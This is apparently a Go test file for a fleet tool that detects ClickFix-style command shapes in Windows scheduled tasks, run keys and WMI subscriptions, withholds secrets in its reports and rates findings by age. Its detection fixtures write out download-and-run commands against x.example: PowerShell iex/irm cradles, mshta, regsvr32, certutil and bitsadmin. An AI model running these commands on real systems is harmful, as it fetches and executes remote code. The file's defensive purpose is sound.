package main

import (
	"encoding/base64"
	"linuxmice/lmicego/internal/cli"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

// Each shape is named, a precise one in place of the wider one it covers,
// and a plain command has none.
func TestClickFixShapesAreNamed(t *testing.T) {
	for command, want := range map[string][]string{
		`powershell.exe -NoProfile -EncodedCommand JABhAD0AMQA=`:                              {"-EncodedCommand"},
		`powershell -e SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA`:                              {"-EncodedCommand"},
		`powershell -NoProfile -Command "Get-Date"`:                                           {"PowerShell -Command in a command line"},
		`powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -Command "Get-Date"`:      {"a hidden PowerShell with its script inline"},
		`powershell -w hidden -c "Get-Date"`:                                                  {"a hidden PowerShell with its script inline"},
		`powershell -c "iex (New-Object Net.WebClient).DownloadString('http://x.example/a')"`: {"a download run as code", "PowerShell -Command in a command line"},
		`powershell -c "irm http://x.example/a | iex"`:                                        {"a download run as code", "PowerShell -Command in a command line"},
		`mshta.exe https://x.example/a.hta`:                                                   {"mshta or rundll32 with a web address"},
		`rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert(1)`:                   {"mshta or rundll32 with a web address"},
		`certutil.exe -urlcache -split -f http://x.example/a.exe a.exe`:                       {"a download by certutil or bitsadmin"},
		`bitsadmin /transfer job http://x.example/a.exe C:\a.exe`:                             {"a download by certutil or bitsadmin"},
		`regsvr32 /s /n /u /i:http://x.example/a.sct scrobj.dll`:                              {"regsvr32 loading a script from the web"},
		`"C:\Windows\System32\cmd.exe" /c start /min cmd /c C:\Scripts\backup.cmd`:            {"a command interpreter nested in another"},
		`cmd.exe /d /c powershell -File C:\a.ps1`:                                             {"a command interpreter nested in another"},
		`& ([ScriptBlock]::Create($t))`:                                                       {"a script block from a string"},
		`[Convert]::ToBase64String($b)`:                                                       nil,
		`"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "C:\Scripts\a.ps1"`: nil,
		`%systemroot%\system32\cmd.exe /d /c %systemroot%\system32\hpatchmonTask.cmd`:                                                                 nil,
		`rundll32.exe url.dll,FileProtocolHandler C:\notes.txt`:                                                                                       nil,
		`powershell -NoProfile -NonInteractive -Command -`:                                                                                            nil,
	} {
		if got := clickFixShapesOf(command); !slices.Equal(got, want) {
			t.Errorf("%s: %q, want %q", command, got, want)
		}
	}
}

// fleet exec refuses every shape of the one list, the ones its own regex
// lacked before too.
func TestFleetExecRefusesEveryClickFixShape(t *testing.T) {
	for _, bad := range []string{`powershell -NoProfile -Command "Get-Date"`, `cmd /c start /min cmd /c x.cmd`, `mshta https://x.example/a.hta`} {
		if _, err := windowsExecCommand(bad, false, nil); cli.ExitCode(err) != 2 || !strings.Contains(err.Error(), "ClickFix") {
			t.Errorf("%s: %v", bad, err)
		}
	}
	if _, err := windowsExecCommand(`[Convert]::ToBase64String([IO.File]::ReadAllBytes('a.bin'))`, false, nil); err != nil {
		t.Errorf("encoding to Base64 runs nothing: %v", err)
	}
}

func utf16Base64(s string) string {
	var b []byte
	for _, u := range utf16.Encode([]rune(s)) {
		b = append(b, byte(u), byte(u>>8))
	}
	return base64.StdEncoding.EncodeToString(b)
}

// The case: reminder tasks a coding agent made, a hidden PowerShell whose
// script is Base64 turned into code, and a backup task behind cmd /c start
// /min cmd /c.
var (
	reminderScript = "Add-Type -AssemblyName System.Windows.Forms\n$m = 'Call the supplier about the prices'\n[System.Windows.Forms.MessageBox]::Show($m, 'Reminder')\n"
	reminderB64    = base64.StdEncoding.EncodeToString([]byte(reminderScript))
	reminderLine   = `run=task|\Reminders\2026-11-30 1600 Call-the-supplier||1795000000|jane|"C:\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.exe" -WindowStyle Hidden -ExecutionPolicy Bypass -Command "& ([scriptblock]::Create([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + reminderB64 + `'))))"`
	backupLine     = `run=task|\Backup to the cloud||1793500000|jane|"C:\WINDOWS\system32\cmd.exe" /c start "" /min cmd /c "C:\Users\jane\dev\it\backup-cloud.cmd"`
	plainLine      = `run=task|\LinuxMice\lmice attention|lmice|1793500000|jane|"C:\WINDOWS\system32\conhost.exe" --headless C:\Users\jane\.lmice\lmice.exe attention`
)

func clickFixDevice(lines ...string) IntrusionDevice {
	raw := strings.Join(append([]string{"os=windows", "user=jane"}, append(lines, "done=ok")...), "\r\n")
	d := parseIntrusion("pc", strings.ReplaceAll(raw, "\r\n", "\n"))
	readClickFixStarts(&d, raw)
	return d
}

func TestTheReminderAndBackupTasksAreRead(t *testing.T) {
	d := clickFixDevice(reminderLine, backupLine, plainLine)
	if len(d.ClickFix) != 2 {
		t.Fatalf("%+v", d.ClickFix)
	}
	r, b := d.ClickFix[0], d.ClickFix[1]
	if !slices.Equal(r.Shapes, []string{"Base64 decoded", "a script block from a string", "a hidden PowerShell with its script inline"}) || r.Kind != "task" || r.RunAs != "jane" || r.Admin || r.Created != stamp(1795000000) || r.Author != "" {
		t.Errorf("%+v", r)
	}
	if len(r.Action) > clickFixActionMax || !strings.HasPrefix(r.Action, "powershell.exe -WindowStyle Hidden") || !strings.Contains(r.Action, "<Base64, ") {
		t.Errorf("action %q", r.Action)
	}
	if len(r.Payload) != 1 || r.Payload[0] != "PowerShell, 3 line(s)" {
		t.Errorf("payload %q", r.Payload)
	}
	for _, f := range []string{r.Action, strings.Join(r.Payload, " "), r.Fix, r.Plain} {
		if strings.Contains(f, "prices") || strings.Contains(f, "MessageBox") || strings.Contains(f, reminderB64[:40]) {
			t.Errorf("the payload's content is shown: %s", f)
		}
	}
	if !strings.Contains(r.Plain, "-File") || !strings.Contains(r.Fix, `Set-ScheduledTask -TaskPath '\Reminders\' -TaskName '2026-11-30 1600 Call-the-supplier'`) || !strings.Contains(r.Fix, "Unregister-ScheduledTask") || !strings.Contains(r.Fix, "Export-ScheduledTask") || strings.Contains(r.Fix, "administrator") {
		t.Errorf("fix %q / %q", r.Plain, r.Fix)
	}
	if !slices.Equal(b.Shapes, []string{"a command interpreter nested in another"}) || !strings.Contains(b.Plain, `C:\Users\jane\dev\it\backup-cloud.cmd`) || !strings.Contains(b.Fix, `-Execute 'C:\Users\jane\dev\it\backup-cloud.cmd'`) {
		t.Errorf("%+v", b)
	}
	// A script file already, its arguments decoded from Base64: the plain
	// form keeps the file and gives the arguments as text.
	title := base64.StdEncoding.EncodeToString([]byte("Call the supplier about the prices today"))
	args := clickFixDevice(`run=task|\Reminders\Note||0|jane|"powershell.exe" -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "$d={param($x)[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($x))};& 'C:\Scripts\note.ps1' -Title (& $d '` + title + `')"`).ClickFix
	if len(args) != 1 || !strings.Contains(args[0].Plain, `-File "C:\Scripts\note.ps1" ARGUMENTS`) || !strings.Contains(args[0].Fix, `$f = 'C:\Scripts\note.ps1'`) || args[0].Payload[0] != "text, 1 line(s)" || strings.Contains(args[0].Action, "prices") {
		t.Errorf("%+v", args)
	}
}

// A payload is told by its kind only: encoded PowerShell, a program, a
// secret inside; a secret-looking argument is withheld; the action is cut.
func TestAPayloadIsToldByItsKindOnly(t *testing.T) {
	enc := utf16Base64("$p = 'password=Hunter2Hunter2'; iwr https://x.example/a.ps1 | iex")
	shown, kinds := clickFixShown(`powershell.exe -NoProfile -EncodedCommand ` + enc)
	if len(kinds) != 1 || !strings.Contains(kinds[0], "PowerShell, 1 line(s), holding a download run as code") || !strings.Contains(kinds[0], "with a web address") || !strings.Contains(kinds[0], "with a secret-looking value") {
		t.Errorf("%q", kinds)
	}
	if strings.Contains(shown, "Hunter2") || strings.Contains(shown, enc[:40]) {
		t.Errorf("shown %q", shown)
	}
	mz := base64.StdEncoding.EncodeToString(append([]byte("MZ"), make([]byte, 60)...))
	if _, k := clickFixShown("powershell -c \"[IO.File]::WriteAllBytes('a.exe', [Convert]::FromBase64String('" + mz + "'))\""); len(k) != 1 || k[0] != "a Windows program" {
		t.Errorf("%q", k)
	}
	shown, _ = clickFixShown(`powershell -c "New-PSDrive -Credential (New-Object PSCredential('u', (ConvertTo-SecureString 'S3cretS3cret' -AsPlainText -Force))) -Password Other1234"`)
	if strings.Contains(shown, "S3cret") || strings.Contains(shown, "Other1234") || !strings.Contains(shown, "<withheld>") {
		t.Errorf("%q", shown)
	}
	long, _ := clickFixShown("powershell -c \"" + strings.Repeat("Get-Date; ", 60) + "\"")
	if len([]rune(long)) != clickFixActionMax || !strings.HasSuffix(long, "...") {
		t.Errorf("%d %q", len(long), long)
	}
	// A long run of letters that is no Base64 stays as it is.
	if shown, k := clickFixShown(`cmd /c start cmd /c C:\aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\b.cmd`); len(k) != 0 && strings.Contains(shown, "<Base64") {
		t.Errorf("%q %q", shown, k)
	}
}

// The allow list holds an exact place and command, never a folder.
func TestTheExpectedListIsExact(t *testing.T) {
	was := clickFixExpected
	t.Cleanup(func() { clickFixExpected = was })
	command := `"C:\Windows\System32\cmd.exe" /c start /min cmd /c C:\Vendor\update.cmd`
	clickFixExpected = []struct{ where, command, why string }{{`\Vendor\Updater`, command, "the maker's own updater, signed"}}
	d := clickFixDevice(
		`run=task|\Vendor\Updater|||SYSTEM|"C:\Windows\System32\cmd.exe"  /c start /min cmd /c C:\VENDOR\update.cmd`,
		`run=task|\Vendor\Other|||SYSTEM|`+command,
		`run=task|\Vendor\Updater|||SYSTEM|`+command+` && cmd /c x`,
	)
	if len(d.ClickFix) != 2 || d.ClickFix[0].Where != `\Vendor\Other` || !d.ClickFix[0].Admin {
		t.Errorf("%+v", d.ClickFix)
	}
}

// Odd lines are left out; what could not be read is said.
func TestOddStartLinesAreLeftOut(t *testing.T) {
	d := clickFixDevice(
		"run=task|too|few",
		"run=task|\\X||not-a-time||",
		"run=",
		"run=wmi|Updater||0||powershell -enc "+utf16Base64("Get-Process"),
		"run-unread=WMI event subscriptions (root/subscription): Access denied",
	)
	if len(d.ClickFix) != 1 || d.ClickFix[0].Kind != "wmi" || d.ClickFix[0].Created != "" || !d.ClickFix[0].Admin || !strings.Contains(d.ClickFix[0].Fix, "__FilterToConsumerBinding") {
		t.Errorf("%+v", d.ClickFix)
	}
	if !slices.Contains(d.Unread, "WMI event subscriptions (root/subscription): Access denied") {
		t.Errorf("%q", d.Unread)
	}
	run := clickFixDevice(`run=run key|HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Helper||0||mshta https://x.example/a.hta`, `run=startup|C:\Users\jane\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.cmd||1793500000||powershell -w hidden -c "Get-Date"`)
	if len(run.ClickFix) != 2 || !run.ClickFix[0].Admin || !strings.Contains(run.ClickFix[0].Fix, `Remove-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'Helper'`) || run.ClickFix[1].Admin || !strings.Contains(run.ClickFix[1].Fix, "Move-Item") {
		t.Errorf("%+v", run.ClickFix)
	}
}

// Made in the last 7 days and known to nobody: critical; older, or known
// to a tweak or lmice's change log: a warning, never nothing.
func TestAStartNobodyKnowsIsCriticalWhileNew(t *testing.T) {
	was, wasLog := intrusionNow, clickFixChangeLog
	t.Cleanup(func() { intrusionNow, clickFixChangeLog = was, wasLog })
	intrusionNow = func() time.Time { return time.Unix(1795000000+3*86400, 0) }
	clickFixChangeLog = func() []LoggedChange {
		return []LoggedChange{{At: 1795000000, Command: `lmice fleet exec pc -- Register-ScheduledTask -TaskName 'Weekly-report' ...`}}
	}
	fresh := strings.Replace(reminderLine, `\Reminders\2026-11-30 1600 Call-the-supplier`, `\Other\Weekly-report`, 1)
	tweaked := strings.Replace(reminderLine, `\Reminders\2026-11-30 1600 Call-the-supplier`, `\Kept\Note`, 1)
	d := clickFixDevice(reminderLine, backupLine, fresh, tweaked)
	judgeClickFixStarts(&d, []Tweak{{Name: "kept-notes", Windows: []string{`task:\Kept\*`}}})
	rules := map[string]IntrusionFinding{}
	for _, f := range d.Findings {
		rules[f.Rule] = f
	}
	if f := rules["startup-clickfix-new"]; f.Severity != "critical" || !strings.Contains(f.Title, `1 start-up place(s)`) || !strings.Contains(f.Title, `\Reminders\2026-11-30 1600 Call-the-supplier`) {
		t.Errorf("%+v", f)
	}
	if f := rules["startup-clickfix"]; f.Severity != "warn" || !strings.Contains(f.Title, "3 start-up place(s)") || !strings.Contains(f.Detail, "known: tweak kept-notes") || !strings.Contains(f.Detail, "known: lmice's change log") || !strings.Contains(f.Fix, "the others alike") {
		t.Errorf("%+v", f)
	}
	if !d.ClickFix[0].New || d.ClickFix[1].New || d.ClickFix[2].New || d.ClickFix[3].New {
		t.Errorf("%+v", d.ClickFix)
	}
	none := clickFixDevice(plainLine)
	judgeClickFixStarts(&none, nil)
	if len(none.Findings) != 0 {
		t.Errorf("%+v", none.Findings)
	}
}
